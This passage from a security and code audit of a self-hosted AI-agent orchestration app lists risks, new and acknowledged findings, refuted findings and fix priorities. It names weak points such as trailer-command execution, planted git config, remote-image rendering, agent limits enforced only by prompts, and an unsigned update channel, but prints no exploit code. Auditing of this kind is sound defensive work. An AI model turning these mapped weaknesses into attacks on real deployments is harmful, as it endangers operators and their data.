- **Update channel as supply chain.** The updater tracks `main`, which is 89% written by the app's own agent identity. A push-capable token anywhere (including a GitHub token given to runs) is a deployer into a root container. The docs say so plainly. There are no tags or signatures (L62).
- **Bus factor and provenance.** One human, one agent account, 300-commit days, rationale in an off-repo board. Whoever takes this over must trust or re-verify a very large body of reasoning written by the system being reviewed.
- **Licence.** Source-available, non-commercial, no permission contact, no inbound terms, unclear status for the one external contribution and for AI-authored code, and a derived seccomp profile with no attribution (L68). This is not legal advice.
- **Data from other projects in a public repo (L69).** If the sibling repos in `validator-spike` are private, their briefs and large diffs are already public in history.
- **Single-process ceiling.** One Node event loop hosts every agent's stdout, the guards, SSE, SQLite and synchronous git probes. It is documented and fits one operator, but it is why several of the failure-path findings (L3, L4, L18) have fleet-wide blast radius.

## Known-and-acknowledged vs. new

**The creator's own docs already admit (and the audit agrees)**
- Session revocation is not enforced at the gate (L22), and the bearer budget lives in edge memory.
- Install/workflow dollar limits are headroom, not reservations (L11), and no aggregate cap ships by default (L12).
- Credentialed git calls do not pin `http.*` (M14), and a planted `.git/config` can run on the operator's host (the git-dir watch "detects; it prevents nothing").
- The chat's boundary is the prompt (M2, "this is a rule rather than a limit"), and the stock sandbox is off and unmeasured in a container (L30, M5).
- Dreaming's "the prompt is the enforcement", with the limits listed under "What this does not cover" (L34-L38).
- Webhooks are one-shot and a lost one is lost (L12 in the run-engine notes); schedule restarts skip windows; task notes are not removable.
- No UI interaction tests (M13), and CI never starts the container (L58).
- Only one local server has been tried (L48); Windows has never been run; the updater under launchd and Linux are unverified.
- Permanent chat and run history (GapRegister O5); line references in `needs-review.md` and `HEALTH-CHECK.md` have drifted; `docs/` are over the 20 KB cap in places.
- The pin is manual and measured on one build (L61); the transcript scan memo concedes same-size rewrites.
- `orchestrator.ts` is being decomposed (M12) and `workflows.ts` has already shrunk.

**New or contradicted by what the docs say**
- H1 (trailer commands) is new in prevention, though the detector knows the key.
- H2 and H3 are not in any doc, and three documents contradict the live audit.
- M1 (remote images), M3 (`save_template`), M4 (`/backups` as a bypass of the `/data` boundary), M7 (same-pid lock), M9 (wikilink bug), M10 (stale `guardFraction` doc) and the false "does nothing until a person acts" and "only unattended start" rationales.
- The ill-conditioned carry-forward (L10) and zero-baseline blind spot, whole-file transcript buffering (L15), no canary for field drift (L17), the unbatched retention delete (L18), unreadable `.partial` litter (L20).
- Run-engine failure paths: L1, L2, L4, L5, L6, L7 and the saved-agent model (L47).
- Several security-reach omissions: the Codex credential (L27), root mount-point fill (L29), plugins (L28), sandbox preflight (L30), `parseVerifyCommand` quotes (L33).
- The stale statements in README, `limits-and-accuracy.md` and `CLAUDE.md` (L66).

## Findings dropped in verification

Checked and refuted, or found to be documented, sound decisions (the verifiers' reason in one line):
1. **orch-a, `reopenFleet` unguarded `JSON.parse` aborts a batch partway** — refuted: `fleetGuardWindows` validates before applying, so the claimed partial application cannot happen through the budget parse.
2. **budget, "Fraction guards depend on an undocumented endpoint and fail open after the door"** — documented, argued trade-off; the surviving, narrower points are in L10.
3. **budget, "per-cycle dollar cap rests on an unmeasured CLI flag, one ending bypasses its branch"** — the "bypass" does not hold, and the project discloses the measurement gap itself.
4. **budget, "a work cycle can forge telemetry to fill the install limit"** — a documented, accepted residual, not a missed flaw.
5. **budget, "guard enforcement at run-creating doors is by convention across about ten call sites"** — documented decision (`window-guard-doors.md`); the narrower "no test enumerates the doors" point is kept in L50.
6. **db, "`run_events` has no kind/ts index and readers scan it with `json_extract`"** — documented trade-off, impact overstated.
7. **landing, "landing claim keyed on exact folder string lets two lands overlap"** — refuted: an isolated run's folder cannot be a repository subdirectory or a differently-cased spelling.
8. **landing, "path-based symlink defences are TOCTOU, the area accumulates point fixes"** — documented, accepted residual.
9. **docker-ci, "entrypoint is fail-open by design"** — documented trade-off; the behaviour is real but intentional and not silent.
10. **tasks-deps, "board authority is only a boundary when the HTTP gate is on"** — documented; the real remainder is the no-auth finding (M6).
11. **agents-providers, "new-model handling is split between a dynamic catalogue and hand-edited pricing"** — documented, reasoned trade-off (strict resolution is deliberate).
12. **tests, "`npm test` fails when the host CLI differs from the pin and CI never runs that tripwire"** — a deliberate canary; the smaller related point is kept in L56.
13. **architecture, "`migrate()` is a 3,100-line function with no versioned migrations"** — documented, idempotent by design; the version-stamp gap is kept as an info item.
14. **architecture, "daemon inside the Next server: one event loop, a 400-line boot hook"** — documented design, reasoning holds; the single-process ceiling is listed under risks.

Also noted as **not a gap**: about 27 `src/lib` modules have no same-named test, but are covered through their re-exporting facades.

**Areas not covered, or covered only partly.** None of the 22 areas failed to return. Gaps in coverage (from the reviewers' own "not examined" lists):
- **No container was built or run.** No Docker, no `docker compose up`, no `smoke-pages`, no browser, no live CLI, no live Anthropic or Codex endpoint, no GitHub Actions history. Every claim about uid dropping, `/proc` readability, bubblewrap, seccomp, file modes inside the container, the lock across containers and the updater under launchd is traced from code and docs. Only the build-verify area ran `npm ci`, typecheck, tests and builds (in a scratch copy).
- **Partly read:**
  - About half of `orchestrator.ts` and `workflows.ts` bodies.
  - `landState.ts`, `review.ts` and `diff.ts`.
  - Most of the UI pages and components (the 20k lines of pages and 33k of components were sampled).
  - `src/lib/piCycle.ts` gate-extension source strings and `toolInventory.ts`.
  - `scripts/apply-stacks.mjs`, the Discord relay, and about 40 `docs/verification/security-*` files.
  - `holdoutExport`/`readback`, most of `proposals/` and `docs/needs-review.md`.
- **Not verified:**
  - Whether `/_next/image` can process `public/icon.svg` under the shipped config, and whether any route uses the Edge runtime (so H2's exploitability is open).
  - How Next 15.5 buffers or caps request bodies (L24).
  - Whether Claude Code's sandbox PID-namespaces tool children (L1).
  - Anthropic's current terms (M8).
  - Whether the sibling repos in `validator-spike` are private (L69).
  - The OAuth token lifetime.
  - Bundle composition and runtime memory or performance.

## Suggested priorities

1. **Bump `next` and `sharp` within the existing range** (lockfile refresh), rerun `npm audit`, and fix the stale CI comment, README paragraph and GapRegister note (H2). Add a scheduled audit or Dependabot. Decide whether `/_next/image` belongs behind the gate.
2. **Close the trailer-command hole** (H1): append trailers in JS or neutralise `trailer.*.command` and `.cmd`, with a failing-first test. Consider the `http.*` and other git-config classes in the same pass (M14).
3. **Break the import cycle that triggers the intermittent build failure** (H3 / M12): move `describeFolder` and `resolveWorkspaceFolder` to a leaf module, add a cycle check to `npm test`, and run the build several times in CI.
4. **Make the stock install match the security story** (M4, M5, M6, M2, M1):
   - chmod backups 0600 and use a root-owned directory;
   - add the host-hooks, `/backups`, chat-child `Bash`, Codex credential and `.git/config` reach items to `docs/security.md`;
   - stop rendering remote images in model-written Markdown and add `img-src`;
   - keep origin and Host checks even with auth off;
   - give chat a read-only GitHub token and untrusted-content language;
   - move `save_template` behind a proposal card.
5. **Decide the terms-of-service question and write it down** (M8): check the current terms for reading the CLI's OAuth token and for unattended fleets on a consumer plan, then add a README section and consider making the usage read opt-in.
6. **Fix the run-engine failure-path edges as one batch** (L1-L7): sweep the process group after leader exit, bound the prompt, contain parser exceptions, make `closeRun` and `hydrateRunState` fail visibly, refund on `buildCycle` throws, and apply "exit plus grace" in `vaultPointer.runChild`. Add the missing "throw after the increment" test.
7. **Repair the docs that tell maintainers what to trust** (M10, L66, L67): correct the `guardFraction` text, the "short list" test description and the README counts. Add a small CI check for beyond-EOF citations, symbol-based citations and the numeric claims, and split the 8 oversize files.
8. **Fix the knowledge wikilink resolution** (M9) with the test it needs, and the cheap correctness items: saved-agent model check (L47), settings PUT typing (L49), login 429 message (L25), NUL bytes in `repoSpend.ts` (L69).
9. **Make the first hour better** (L63, L65, L64): detect the Linux uid mismatch and a too-small Docker VM at boot, correct the `CLAUDE_HOME` and "sign in with `claude`" guidance, pre-flight the isolation downgrade, and trim `.dockerignore`.
10. **Give the project a release and ownership story** (L62, L68, L70): tags and a changelog, an updater that tracks tags, SECURITY.md, CONTRIBUTING with inbound terms, a NOTICE for the derived seccomp profile, a short human architecture page, and a minimal lint config (`no-floating-promises`, `switch-exhaustiveness-check`).
11. **Longer term:**
    - Keep decomposing `orchestrator.ts` and `workflows.ts`, and put the provider rules behind adapter capabilities (M11, M12).
    - Add UI interaction tests for the few state machines that matter (M13).
    - Run the container, entrypoint and git-version-sensitive tests in CI (L58).
    - Add owner-gated backups and a pre-migration snapshot (L19).
    - Consider tiering the optional subsystems (L70).
